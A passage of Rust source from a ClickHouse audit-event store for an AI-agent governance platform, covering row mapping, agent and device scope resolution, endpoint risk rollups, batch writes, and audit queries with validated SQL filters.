            rule_id,
            policy_hash: row.policy_hash,
            advice,
            decision_source: row.decision_source,
            risk_score: row.risk_score,
            severity: None,
            classification: None,
            request_id: None,
            source_ip: None,
            http_context: None,
            before_value: None,
            after_value: None,
            changed_fields: None,
            // These four columns are nullable on the row; map
            // Some-empty back to Some(empty) and None to None.
            operator_id: row.operator_id,
            // The operator who performed an admin action — the audit's "who".
            // Persisted unmasked (operator accountability, not subject PII), so
            // surface it on read; empty string collapses to None.
            operator_email: row.operator_email.filter(|s| !s.is_empty()),
            operator_role: row.operator_role.filter(|s| !s.is_empty()),
            tags: None,
            risk_decomposition: row
                .risk_decomposition
                .as_deref()
                .and_then(|s| serde_json::from_str(s).ok()),
            detail,
            user_id: to_opt(row.user_id),
            user_email: to_opt(row.user_email),
            user_trust: to_opt(row.user_trust),
            agent_user_id: row.agent_user_id,
            // Collapse "" → None symmetric with the encode in
            // `From<&AuditEvent>`; preserves "absent vs no-login" at the
            // Rust boundary.
            user_tier: to_opt(row.user_tier),
            // W14: collapse "" → None symmetric with the encode in
            // `From<&AuditEvent>`; preserves "absent vs present" at the Rust
            // boundary. Non-MCP rows carry NULL/'' and surface as None.
            mcp_server_id: to_opt(row.mcp_server_id),
            resource_id: to_opt(row.resource_id),
            trace_id: to_opt(row.trace_id),
            span_id: row.span_id,
            parent_span_id: row.parent_span_id,
            sequence_no: row.sequence_no,
            // Round-trip governing-revision attribution. Older
            // rows carry NULL across all three columns and surface as None
            // on the canonical event. Microsecond → DateTime conversion
            // saturates at i64 bounds (well past 2262), mirroring
            // `datetime_from_micros` for endpoint audit rows.
            governing_revision_id: row.governing_revision_id,
            governing_revision_hash: row.governing_revision_hash,
            acl_resolver_resolved_at: row
                .acl_resolver_resolved_at
                .and_then(DateTime::<Utc>::from_timestamp_micros),
            // Round-trip the HITL grant id + cache_hit
            // boolean. `hitl_grant_id` is `Nullable(UUID)` on disk so
            // `None` carries straight through; `cache_hit` is a `Bool`
            // primitive that defaults to `false` for legacy rows.
            hitl_grant_id: row.hitl_grant_id,
            cache_hit: row.cache_hit,
            // eP1a: round-trip the R22 governed-turn correlation id. The read
            // path silently drops unlisted fields, so this MUST be explicit.
            // None on disk (legacy + non-R22 rows) stays None on the event.
            turn_id: row.turn_id,
            // eP1b: round-trip the turn latency. Stored as `i64` ms on the
            // `Nullable(Int64)` column; cast back to the canonical `u64`. A
            // negative on-disk value (never written by the engine) is clamped
            // to 0 by the unsigned cast guard. None on disk stays None.
            latency_ms: row.latency_ms.map(|ms| ms.max(0) as u64),
            // eP1f: round-trip the token counts + best-effort cost. The read
            // path silently drops unlisted fields, so these MUST be explicit.
            // `Nullable(UInt64)`/`Nullable(Float64)` carry straight back as
            // `Option<u64>`/`Option<f64>`; None on disk stays None.
            prompt_tokens: row.prompt_tokens,
            completion_tokens: row.completion_tokens,
            cost_usd: row.cost_usd,
            // Y06: round-trip the masking-key fingerprint. None on disk
            // (legacy rows + no-PII rows) stays None on the canonical event.
            pii_key_id: row.pii_key_id,
            field_sensitivity: std::collections::HashMap::new(),
            field_labels: std::collections::HashMap::new(),
            // Δ-AUDIT — lift the on-disk `dim_overflow Map(String,String)`
            // back into the canonical `AuditEvent.dimensions` field so
            // downstream consumers (audit JSON render, chip predicates,
            // SIEM mappers) can read dimensions back-out without a
            // second query. The write path is symmetric (see
            // `impl From<&AuditEvent> for ClickHouseAuditRow` at
            // `dim_overflow:` block above). Empty `dim_overflow` collapses
            // to an empty map at no allocation cost.
            dimensions: row
                .dim_overflow
                .into_iter()
                .map(|(k, v)| (k, agentum_core::models::audit::DimensionValue::String(v)))
                .collect(),
        })
    }
}

impl ClickHouseAuditStore {
    /// Pre-resolve every unique `agent_id` in a batch to its
    /// `ProjectScope` using the `AgentResolver`. Returns a map
    /// keyed by the borrowed `agent_id` string so the per-row writer
    /// loop can fill the new `workspace_id` / `project_id` columns
    /// without an await inside the loop.
    ///
    /// `buffer_unordered(16)` caps concurrent Postgres queries on a
    /// cold cache. Steady state with a warm moka cache is sub-microsecond
    /// per lookup. Resolver errors are demoted to `None` and logged —
    /// audit data preservation outranks scope-column completeness; a
    /// transient Postgres blip should never drop an audit batch.
    async fn resolve_scopes_for_audit_events(
        &self,
        events: &[AuditEvent],
    ) -> std::collections::HashMap<String, Option<ProjectScope>> {
        use futures::stream::{self, StreamExt};

        // Take owned `String` keys up front so the spawned futures
        // don't borrow from `events`.
        let unique: std::collections::HashSet<String> = events
            .iter()
            .filter(|e| !e.agent_id.is_empty())
            .map(|e| e.agent_id.clone())
            .collect();

        if unique.is_empty() {
            return std::collections::HashMap::new();
        }

        let resolver = self.agent_resolver.clone();
        let pairs: Vec<(String, Option<ProjectScope>)> = stream::iter(unique)
            .map(|owned| {
                let resolver = resolver.clone();
                async move {
                    match resolver.resolve(&owned).await {
                        Ok(scope) => (owned, scope),
                        Err(e) => {
                            tracing::debug!(
                                error = %e,
                                agent_id = %owned,
                                "WS-14 agent_resolver error during audit write; leaving scope NULL"
                            );
                            (owned, None)
                        }
                    }
                }
            })
            .buffer_unordered(16)
            .collect()
            .await;

        pairs.into_iter().collect()
    }

    /// Sibling of `resolve_scopes_for_audit_events` for endpoint
    /// audit rows. Keyed on `EndpointAuditRow.agent_id`, which is a
    /// `Uuid` (vs. the cloud audit row's `String`). Returns a UUID-keyed
    /// map so the writer loop can drop the resolved `Uuid`s directly
    /// into the `Nullable(UUID)` columns without a re-parse.
    async fn resolve_scopes_for_endpoint_rows(
        &self,
        rows: &[EndpointAuditRow],
    ) -> std::collections::HashMap<uuid::Uuid, Option<ProjectScope>> {
        use futures::stream::{self, StreamExt};

        let unique: std::collections::HashSet<uuid::Uuid> =
            rows.iter().map(|r| r.agent_id).collect();

        if unique.is_empty() {
            return std::collections::HashMap::new();
        }

        let resolver = self.agent_resolver.clone();
        let pairs: Vec<(uuid::Uuid, Option<ProjectScope>)> = stream::iter(unique)
            .map(|id| {
                let resolver = resolver.clone();
                async move {
                    let key = id.to_string();
                    match resolver.resolve(&key).await {
                        Ok(scope) => (id, scope),
                        Err(e) => {
                            tracing::debug!(
                                error = %e,
                                agent_id = %id,
                                "WS-14 agent_resolver error during endpoint audit write; \
                                 leaving scope NULL"
                            );
                            (id, None)
                        }
                    }
                }
            })
            .buffer_unordered(16)
            .collect()
            .await;

        pairs.into_iter().collect()
    }

    /// Endpoint-plane scope resolution keyed on `device_id`.
    ///
    /// Endpoint events originate from a device's shield daemon; the
    /// row's `agent_id` is one of (potentially many, post-multi-agent)
    /// bindings on the device. The authoritative scope is the project
    /// that *owns the device*, looked up via [`DeviceResolver`].
    ///
    /// Per-device cache hit short-circuits a DB round trip; un-onboarded
    /// devices return `None` and the caller falls back to the
    /// `AgentResolver` before quarantining the row with NULL columns.
    /// Errors are demoted to `None` and a debug-level log line — the
    /// audit write path is fail-OPEN (data-plane invariant: never 5xx
    /// the device).
    async fn resolve_endpoint_scopes_by_device(
        &self,
        rows: &[EndpointAuditRow],
    ) -> std::collections::HashMap<uuid::Uuid, Option<ProjectScope>> {
        use futures::stream::{self, StreamExt};

        let unique: std::collections::HashSet<uuid::Uuid> =
            rows.iter().map(|r| r.device_id).collect();

        if unique.is_empty() {
            return std::collections::HashMap::new();
        }

        let resolver = self.device_resolver.clone();
        let pairs: Vec<(uuid::Uuid, Option<ProjectScope>)> = stream::iter(unique)
            .map(|id| {
                let resolver = resolver.clone();
                async move {
                    let key = id.to_string();
                    match resolver.resolve(&key).await {
                        Ok(scope) => (id, scope),
                        Err(e) => {
                            tracing::debug!(
                                error = %e,
                                device_id = %id,
                                "WS-MC-06 device_resolver error during endpoint audit write; \
                                 leaving scope NULL — agent_resolver fallback next"
                            );
                            (id, None)
                        }
                    }
                }
            })
            .buffer_unordered(8)
            .collect()
            .await;

        pairs.into_iter().collect()
    }

    /// Endpoint-plane risk rollup at Project scope — groups
    /// `endpoint_audit_events` by `fleet_id` WHERE `project_id = ?`.
    ///
    /// Rows with `fleet_id IS NULL` (unfleeted / individual devices) are
    /// folded into a single synthetic "Individual devices" child rather than
    /// dropped (endpoint-plane risk-rollup design §5.2). Fleet children carry
    /// an empty `name`; the caller resolves `fleets.name` via Postgres.
    async fn query_risk_endpoint_project(
        &self,
        filter: &RiskAggregateFilter,
        since_micros: i64,
        until_micros: i64,
    ) -> Result<RiskAggregateResult, AgentumError> {
        let parent = filter.parent_id.ok_or_else(|| {
            AgentumError::AuditQuery("Project scope requires parent_id".to_string())
        })?;

        // `multiIf` maps the NULL-fleet group to a sentinel so it survives the
        // GROUP BY (ClickHouse cannot GROUP BY a Nullable and re-emit NULL as a
        // distinct decodeable string). Task 11 resolves the sentinel into the
        // synthetic "Individual devices" child.
        let sql = "
            SELECT
                CAST(multiIf(isNull(fleet_id), '__individual__', toString(fleet_id)) AS String) AS child_id,
                countIf(health_state = 'shield_broken')  AS shield_broken,
                countIf(health_state = 'shield_quiet')   AS shield_quiet,
                countIf(severity_band = 'critical')      AS alerts_critical,
                countIf(severity_band = 'high')          AS alerts_high,
                countIf(anomaly_kind = 'new_capability') AS anomaly_new_capability
            FROM endpoint_audit_events
            WHERE tenant_id = ?
              AND project_id = ?
              AND occurred_at >= fromUnixTimestamp64Micro(?)
              AND occurred_at <  fromUnixTimestamp64Micro(?)
            GROUP BY child_id
        ";

        #[derive(clickhouse::Row, serde::Deserialize)]
        struct EndpointRawRow {
            child_id: String,
            shield_broken: u64,
            shield_quiet: u64,
            alerts_critical: u64,
            alerts_high: u64,
            anomaly_new_capability: u64,
        }

        let rows: Vec<EndpointRawRow> = self
            .client
            .query(sql)
            .bind(filter.tenant_id)
            .bind(parent)
            .bind(since_micros)
            .bind(until_micros)
            .fetch_all::<EndpointRawRow>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        let mut children: Vec<RiskChildAgg> = rows
            .into_iter()
            .filter_map(|r| {
                // Unfleeted devices collapse into one synthetic child; real
                // fleets parse to their UUID (skip un-parseable ids defensively).
                let (entity_id, name) = if r.child_id == "__individual__" {
                    (Uuid::nil(), "Individual devices".to_string())
                } else {
                    (Uuid::parse_str(&r.child_id).ok()?, String::new())
                };
                let signals = RiskSignalCounts {
                    shield_broken: r.shield_broken,
                    shield_quiet: r.shield_quiet,
                    alerts_critical: r.alerts_critical,
                    alerts_high: r.alerts_high,
                    anomaly_new_capability: r.anomaly_new_capability,
                    hitl_waiting_long: 0, // no HITL at the endpoint plane
                };
                Some(RiskChildAgg {
                    entity_id,
                    band: band_from_risk_counts(&signals),
                    name,
                    signals,
                })
            })
            .collect();

        // Sort: worst-band-first, tiebreak (alerts_critical + alerts_high) desc,
        // then entity_id asc for a stable deterministic order.
        children.sort_by(|a, b| {
            risk_band_ord(b.band)
                .cmp(&risk_band_ord(a.band))
                .then(
                    (b.signals.alerts_critical + b.signals.alerts_high)
                        .cmp(&(a.signals.alerts_critical + a.signals.alerts_high)),
                )
                .then(a.entity_id.cmp(&b.entity_id))
        });

        let overall_counts = risk_sum_counts(&children);
        let overall_band = children
            .iter()
            .map(|c| c.band)
            .fold(RiskBand::Ok, RiskBand::max);

        Ok(RiskAggregateResult {
            overall_band,
            overall_counts,
            children,
        })
    }

    /// Endpoint-plane risk rollup at Fleet scope — groups
    /// `endpoint_audit_events` by `device_id` WHERE `fleet_id = ?`.
    ///
    /// Identical SELECT shape to [`query_risk_endpoint_project`] except the
    /// filter is on `fleet_id` and the grouping is on `device_id`. Device
    /// children carry an empty `name`; the caller resolves device labels.
    async fn query_risk_endpoint_fleet(
        &self,
        filter: &RiskAggregateFilter,
        since_micros: i64,
        until_micros: i64,
    ) -> Result<RiskAggregateResult, AgentumError> {
        let parent = filter.parent_id.ok_or_else(|| {
            AgentumError::AuditQuery("Fleet scope requires parent_id".to_string())
        })?;

        let sql = "
            SELECT
                toString(device_id) AS child_id,
                countIf(health_state = 'shield_broken')  AS shield_broken,
                countIf(health_state = 'shield_quiet')   AS shield_quiet,
                countIf(severity_band = 'critical')      AS alerts_critical,
                countIf(severity_band = 'high')          AS alerts_high,
                countIf(anomaly_kind = 'new_capability') AS anomaly_new_capability
            FROM endpoint_audit_events
            WHERE tenant_id = ?
              AND fleet_id = ?
              AND occurred_at >= fromUnixTimestamp64Micro(?)
              AND occurred_at <  fromUnixTimestamp64Micro(?)
            GROUP BY device_id
        ";

        #[derive(clickhouse::Row, serde::Deserialize)]
        struct EndpointRawRow {
            child_id: String,
            shield_broken: u64,
            shield_quiet: u64,
            alerts_critical: u64,
            alerts_high: u64,
            anomaly_new_capability: u64,
        }

        let rows: Vec<EndpointRawRow> = self
            .client
            .query(sql)
            .bind(filter.tenant_id)
            .bind(parent)
            .bind(since_micros)
            .bind(until_micros)
            .fetch_all::<EndpointRawRow>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        let mut children: Vec<RiskChildAgg> = rows
            .into_iter()
            .filter_map(|r| {
                let entity_id = Uuid::parse_str(&r.child_id).ok()?;
                let signals = RiskSignalCounts {
                    shield_broken: r.shield_broken,
                    shield_quiet: r.shield_quiet,
                    alerts_critical: r.alerts_critical,
                    alerts_high: r.alerts_high,
                    anomaly_new_capability: r.anomaly_new_capability,
                    hitl_waiting_long: 0,
                };
                Some(RiskChildAgg {
                    entity_id,
                    band: band_from_risk_counts(&signals),
                    name: String::new(),
                    signals,
                })
            })
            .collect();

        children.sort_by(|a, b| {
            risk_band_ord(b.band)
                .cmp(&risk_band_ord(a.band))
                .then(
                    (b.signals.alerts_critical + b.signals.alerts_high)
                        .cmp(&(a.signals.alerts_critical + a.signals.alerts_high)),
                )
                .then(a.entity_id.cmp(&b.entity_id))
        });

        let overall_counts = risk_sum_counts(&children);
        let overall_band = children
            .iter()
            .map(|c| c.band)
            .fold(RiskBand::Ok, RiskBand::max);

        Ok(RiskAggregateResult {
            overall_band,
            overall_counts,
            children,
        })
    }
}

#[async_trait]
impl AuditStore for ClickHouseAuditStore {
    /// Expose the embedded `clickhouse::Client` so downstream crates
    /// (e.g. `agentum-lifecycle::behavioral`) can run analytical queries
    /// against `audit_events` without re-opening a connection or leaking the
    /// concrete `ClickHouseAuditStore` type through `Arc<dyn AuditStore>`.
    fn clickhouse_client(&self) -> Option<&clickhouse::Client> {
        Some(&self.client)
    }

    async fn write_batch(&self, events: &[AuditEvent]) -> Result<(), AgentumError> {
        if events.is_empty() {
            return Ok(());
        }

        // Batch-resolve `agent_id` → `ProjectScope` for every
        // unique non-empty agent in the batch. Pre-resolving up front
        // avoids an N-row Postgres round-trip inside the per-row INSERT
        // loop; the resolver is cached (5 min TTL) so steady-state hits
        // are O(1). `buffer_unordered(16)` caps in-flight Postgres
        // queries on a cold cache. `None`
        // returns are normal (un-onboarded agents) and surface as NULL
        // columns on the row.
        let scope_lookup = self.resolve_scopes_for_audit_events(events).await;

        // Batch-resolve unique tenant_ids → tier (TB1-followup). Pre-resolving
        // up front avoids N Postgres round-trips inside the per-row loop; the
        // `TenantTierResolver` is cached (5 min TTL). `buffer_unordered(8)`
        // caps in-flight Postgres queries on a cold cache. "unknown" falls
        // into the 365-day safe arm. Mirrors the scope-resolution pattern
        // above and the endpoint-plane `fetch_tenant_tier_lenient`.
        let tier_lookup: std::collections::HashMap<String, String> = {
            use futures::stream::{self, StreamExt};
            let unique_tenants: std::collections::HashSet<String> = events
                .iter()
                .filter(|e| !e.tenant_id.is_empty())
                .map(|e| e.tenant_id.clone())
                .collect();
            let resolver = self.tier_resolver.clone();
            stream::iter(unique_tenants)
                .map(|tid| {
                    let resolver = resolver.clone();
                    async move {
                        let tier = resolver.resolve(&tid).await;
                        (tid, tier)
                    }
                })
                .buffer_unordered(8)
                .collect()
                .await
        };

        let mut insert = self
            .client
            .insert("audit_events")
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        for ev in events {
            let mut row = ClickHouseAuditRow::from(ev);
            // Stamp the resolved tier so the per-tier ClickHouse TTL fires.
            // Empty `tenant_id` (administrative rows with no tenant) and
            // resolver misses land as "unknown" → 365-day arm.
            row.tenant_tier = tier_lookup
                .get(ev.tenant_id.as_str())
                .cloned()
                .unwrap_or_else(|| "unknown".to_string());
            // Scope-resolution carve-out (security-sensitive).
            // The source of authoritative
            // `workspace_id` / `project_id` depends on whether this row
            // belongs to an agent:
            //
            //   * AGENT event (non-empty `agent_id`): the `AgentResolver` is
            //     the ONLY authoritative source. An agent cannot forge its
            //     own workspace/project — any caller-supplied scope is
            //     discarded and refilled solely from the resolver. This is
            //     the original forgery guard, UNCHANGED.
            //
            //   * ADMINISTRATIVE event (empty `agent_id`): there is no agent
            //     to resolve against. These rows (workspace/member/grant
            //     mutations, tenant create, …) are server-constructed in
            //     scope-checked route handlers — the `workspace_id` /
            //     `project_id` were set from the URL path AFTER
            //     `require_action` authorized the operator against that
            //     scope, so they are authoritative, not a forgery surface.
            //     Pass the caller-supplied scope through. Empty agent_id is
            //     the discriminator for "not an agent event" (we do
            //     NOT additionally gate on event_type, to avoid silently
            //     dropping scope on future administrative event types).
            if !ev.agent_id.is_empty() {
                row.workspace_id = None;
                row.project_id = None;
                if let Some(Some(scope)) = scope_lookup.get(ev.agent_id.as_str()) {
                    row.workspace_id = Some(scope.workspace_id.to_string());
                    row.project_id = Some(scope.project_id.to_string());
                }
            } else {
                row.workspace_id = ev.workspace_id.clone();
                row.project_id = ev.project_id.clone();
            }
            insert
                .write(&row)
                .await
                .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        }

        insert
            .end()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        // Emit one `audit.event` usage
        // row per `(tenant, workspace, project)` tuple in the batch.
        // `quantity` carries the per-scope event count so the consumer at
        // `tenant_usage.rs` (SUM(quantity) rollup) sees the true event
        // total instead of one-row-per-batch. Fire-and-forget — billing
        // must never fail the audit write.
        if self.usage_emitter.is_enabled() {
            let mut bucket: std::collections::HashMap<(String, Option<Uuid>, Option<Uuid>), i64> =
                std::collections::HashMap::new();
            for evt in events {
                // Re-resolve scope from the same pre-resolved map used
                // for the ClickHouse INSERT so per-tenant rollups match
                // the audit row's `workspace_id` / `project_id` exactly.
                // Mirrors the carve-out above: agent rows take
                // resolver scope, administrative rows (empty agent_id) take
                // the authoritative caller-supplied scope.
                let (ws, prj) = if evt.agent_id.is_empty() {
                    (
                        evt.workspace_id
                            .as_deref()
                            .and_then(|s| Uuid::parse_str(s).ok()),
                        evt.project_id
                            .as_deref()
                            .and_then(|s| Uuid::parse_str(s).ok()),
                    )
                } else if let Some(Some(scope)) = scope_lookup.get(evt.agent_id.as_str()) {
                    (Some(scope.workspace_id), Some(scope.project_id))
                } else {
                    (None, None)
                };
                *bucket.entry((evt.tenant_id.clone(), ws, prj)).or_insert(0) += 1;
            }
            for ((tenant_id, ws, prj), qty) in bucket {
                self.usage_emitter.emit_best_effort(
                    tenant_id,
                    ws,
                    prj,
                    "audit.event",
                    qty,
                    serde_json::json!({}),
                );
            }
        }

        Ok(())
    }

    async fn query(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        event_type: Option<&str>,
        event_types: &[String],
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        user_email: Option<&str>,
        user_trust: Option<&str>,
        resource_id: Option<&str>,
        tool: Option<&str>,
        tool_patterns: &[String],
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        dim: &HashMap<String, String>,
        limit: u32,
        offset: i64,
        include_inbound_super_admin: bool,
        decision_source: Option<&str>,
        turn_id: Option<&str>,
        agent_user_id: Option<&str>,
        session_id: Option<&str>,
        mcp_server_id: Option<&str>,
        user_tier: Option<&str>,
    ) -> Result<Vec<AuditEvent>, AgentumError> {
        self.query_refined(
            tenant_id,
            agent_id,
            event_type,
            event_types,
            from,
            to,
            user_email,
            user_trust,
            resource_id,
            tool,
            tool_patterns,
            workspace_id,
            project_id,
            dim,
            limit,
            offset,
            include_inbound_super_admin,
            decision_source,
            turn_id,
            agent_user_id,
            session_id,
            mcp_server_id,
            user_tier,
            &AuditFeedRefine::default(),
        )
        .await
    }

    async fn query_refined(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        event_type: Option<&str>,
        event_types: &[String],
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        user_email: Option<&str>,
        user_trust: Option<&str>,
        resource_id: Option<&str>,
        tool: Option<&str>,
        tool_patterns: &[String],
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        dim: &HashMap<String, String>,
        limit: u32,
        offset: i64,
        include_inbound_super_admin: bool,
        decision_source: Option<&str>,
        turn_id: Option<&str>,
        agent_user_id: Option<&str>,
        session_id: Option<&str>,
        mcp_server_id: Option<&str>,
        user_tier: Option<&str>,
        refine: &AuditFeedRefine,
    ) -> Result<Vec<AuditEvent>, AgentumError> {
        // V01a — dim filter shape + cap guard. Fires BEFORE the
        // column-existence probe so unknown keys and budget breaches
        // surface as 400s without a CH round-trip.
        validate_dim_filters(dim)?;
        // Build the WHERE clause dynamically — the clickhouse crate's `.bind()` only
        // supports positional parameters for values, not optional predicate injection.
        // To prevent SQL injection we validate inputs before interpolation:
        //   - tenant_id/agent_id must be a valid UUID (hex digits and hyphens only)
        //   - event_type must match a known AuditEventType string (whitelist)
        let mut conditions: Vec<String> = Vec::new();

        if let Some(tid) = tenant_id {
            if !tid.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid tenant_id format: {tid}"
                )));
            }
            // When widening, the SuperAdmin escape-hatch surfaces
            // cross-tenant actions whose `target_tenant_id` equals the
            // caller's tenant. Tenant value is already format-validated
            // above so embedding it twice is safe. The OR-clause forces
            // ClickHouse to merge results from two slices of the
            // (tenant_id, ts, agent_id, event_id) ORDER BY; for tenants
            // where SuperAdmin actions are rare (dominant case) the
            // right-hand disjunct contributes near-empty work.
            if include_inbound_super_admin {
                conditions.push(format!(
                    "(tenant_id = '{tid}' OR target_tenant_id = '{tid}')"
                ));
            } else {
                conditions.push(format!("tenant_id = '{tid}'"));
            }
        }

        if let Some(aid) = agent_id {
            // Accept UUIDs and UUID-like strings only (hex + hyphens).
            if !aid.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_id format: {aid}"
                )));
            }
            conditions.push(format!("agent_id = '{aid}'"));
        }
        if let Some(et) = event_type {
            if !VALID_EVENT_TYPES.contains(&et) {
                return Err(AgentumError::AuditQuery(format!(
                    "unknown event_type: {et}"
                )));
            }
            conditions.push(format!("event_type = '{et}'"));
        }
        // Multi-value `event_types` filter → `event_type IN
        // ('a','b',…)`. The clickhouse driver does NOT parameterize these
        // predicates, so each value passes BOTH the `VALID_EVENT_TYPES`
        // whitelist (same as the single `event_type` above) AND the
        // `ch_string_safe` injection boundary used by `tool_patterns`.
        // Composes (AND) with the single `event_type` filter when both set.
        if !event_types.is_empty() {
            let mut quoted: Vec<String> = Vec::with_capacity(event_types.len());
            for et in event_types {
                if !VALID_EVENT_TYPES.contains(&et.as_str()) {
                    return Err(AgentumError::AuditQuery(format!(
                        "unknown event_type: {et}"
                    )));
                }
                if !ch_string_safe(et) {
                    return Err(AgentumError::AuditQuery(format!(
                        "invalid event_type format: {et}"
                    )));
                }
                quoted.push(format!("'{et}'"));
            }
            conditions.push(format!("event_type IN ({})", quoted.join(",")));
        }
        if let Some(f) = from {
            conditions.push(format!("ts >= toDateTime({})", f.timestamp()));
        }
        if let Some(t) = to {
            conditions.push(format!("ts <= toDateTime({})", t.timestamp()));
        }
        if let Some(ue) = user_email {
            // Use ch_string_safe: guards against both ' (breakout) and \ (when
            // allow_backslash_escapes=1 is set on the server).
            if !ch_string_safe(ue) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid user_email format: {ue}"
                )));
            }
            conditions.push(format!("user_email = '{ue}'"));
        }
        if let Some(ut) = user_trust {
            if !ch_string_safe(ut) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid user_trust format: {ut}"
                )));
            }
            conditions.push(format!("user_trust = '{ut}'"));
        }
        if let Some(rid) = resource_id {
            if !ch_string_safe(rid) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid resource_id format: {rid}"
                )));
            }
            conditions.push(format!("resource_id = '{rid}'"));
        }
        // `tool` values contain '.' and may contain '%'
        // (wildcard) but must not contain ' or \. The clickhouse driver
        // does NOT parameterize WHERE predicates here, so `ch_string_safe`
        // is the injection boundary — the SAME guard the string filters
        // above use. `%` selects LIKE vs exact match.
        if let Some(t) = tool {
            if !ch_string_safe(t) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid tool format: {t}"
                )));
            }
            if t.contains('%') {
                conditions.push(format!("tool LIKE '{t}'"));
            } else {
                conditions.push(format!("tool = '{t}'"));
            }
        }
        // Multi-pattern `tool` filter (OR-of-LIKEs). Each
        // pattern is `ch_string_safe`'d before interpolation. Landing
        // surface for the `/tenant/audit/changes` preset.
        if !tool_patterns.is_empty() {
            let mut ors: Vec<String> = Vec::with_capacity(tool_patterns.len());
            for p in tool_patterns {
                if !ch_string_safe(p) {
                    return Err(AgentumError::AuditQuery(format!(
                        "invalid tool pattern: {p}"
                    )));
                }
                ors.push(format!("tool LIKE '{p}'"));
            }
            conditions.push(format!("({})", ors.join(" OR ")));
        }
        // Opt-in scope narrowing. Validators use the same
        // hex+hyphen UUID-shape predicate as `tenant_id`/`agent_id`
        // above (workspace/project ids are UUIDs at the API boundary).
        // `=` against ClickHouse `Nullable(String)` returns NULL (not
        // false) for un-populated rows, excluding historical data —
        // the desired behaviour for a narrowed query.
        if let Some(ws) = workspace_id {
            if !ws.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid workspace_id format: {ws}"
                )));
            }
            conditions.push(format!("workspace_id = '{ws}'"));
        }
        if let Some(prj) = project_id {
            if !prj.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid project_id format: {prj}"
                )));
            }
            conditions.push(format!("project_id = '{prj}'"));
        }
        // LOG-R1c — server-side facet filters. Interpolated through the
        // same `ch_string_safe` guard `user_trust`/`resource_id` use.
        if let Some(ds) = decision_source {
            if !ch_string_safe(ds) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid decision_source: {ds}"
                )));
            }
            conditions.push(format!("decision_source = '{ds}'"));
        }
        if let Some(tid) = turn_id {
            if !ch_string_safe(tid) {
                return Err(AgentumError::AuditQuery(format!("invalid turn_id: {tid}")));
            }
            conditions.push(format!("turn_id = '{tid}'"));
        }
        // SUC-UI-1a — identity/session pivot filters. Real ClickHouse columns
        // populated at ingest (see `audit_ingest.rs`). Interpolated through the
        // same `ch_string_safe` guard `user_email`/`resource_id` use — the
        // driver does not parameterize these WHERE predicates. `None` adds no
        // predicate (additive + backward-compatible).
        if let Some(auid) = agent_user_id {
            if !ch_string_safe(auid) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_user_id: {auid}"
                )));
            }
            conditions.push(format!("agent_user_id = '{auid}'"));
        }
        if let Some(sid) = session_id {
            if !ch_string_safe(sid) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid session_id: {sid}"
                )));
            }
            conditions.push(format!("session_id = '{sid}'"));
        }
        if let Some(msid) = mcp_server_id {
            if !ch_string_safe(msid) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid mcp_server_id: {msid}"
                )));
            }
            conditions.push(format!("mcp_server_id = '{msid}'"));
        }
        if let Some(ut) = user_tier {
            if !ch_string_safe(ut) {
                return Err(AgentumError::AuditQuery(format!("invalid user_tier: {ut}")));
            }
            conditions.push(format!("user_tier = '{ut}'"));
        }

        // V01a — dim pushdown. Entries are sorted by key so the
        // generated SQL is stable across HashMap iteration orders (test
        // assertions on SQL shape, and ClickHouse's per-query cache,
        // both benefit). Each value flows through `.bind()` rather than
        // string interpolation; the column name (`dim_<key>`) is safe
        // because `validate_dim_filters` enforces the
        // `^[a-z][a-z0-9_]{0,31}$` shape.
        // `ensure_dim_column_exists` surfaces `DimensionNotMaterialized`
        // rather than letting a missing column return zero rows silently
        // (V01a Risk #1).
        let mut dim_sorted: Vec<(&String, &String)> = dim.iter().collect();
        dim_sorted.sort_by(|a, b| a.0.cmp(b.0));
        for (key, _) in &dim_sorted {
            self.ensure_dim_column_exists(key).await?;
            conditions.push(format!("dim_{key} = ?"));
        }
        // U2 — operator-feed refinements. Pushed AFTER the dim predicates so
        // the free-text `?` bind follows the dim binds in placeholder order.
        let (refine_conds, refine_text) = ch_feed_refine_conditions(refine)?;
        conditions.extend(refine_conds);

        let where_clause = if conditions.is_empty() {
            String::new()
        } else {
            format!("WHERE {}", conditions.join(" AND "))
        };

        let sql = format!(
            "SELECT ?fields FROM audit_events {} ORDER BY ts DESC LIMIT {} OFFSET {}{}",
            where_clause,
            limit,
            offset,
            ch_feed_refine_settings(refine),
        );

        let mut q = self.client.query(&sql);
        for (_, value) in &dim_sorted {
            q = q.bind(*value);
        }
        if let Some(ref text) = refine_text {
            q = q.bind(text.as_str());
        }
        let rows = q
            .fetch_all::<ClickHouseAuditRow>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        rows.into_iter()
            .map(AuditEvent::try_from)
            .collect::<Result<Vec<_>, _>>()
    }

    async fn get_event_by_id(
        &self,
        tenant_id: &str,
        event_id: &str,
    ) -> Result<Option<AuditEvent>, AgentumError> {
        // Defence-in-depth input validation — both predicates are already
        // tenant-scoped at the API layer, but we re-validate before any
        // SQL interpolation per the same convention as `query()`.
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
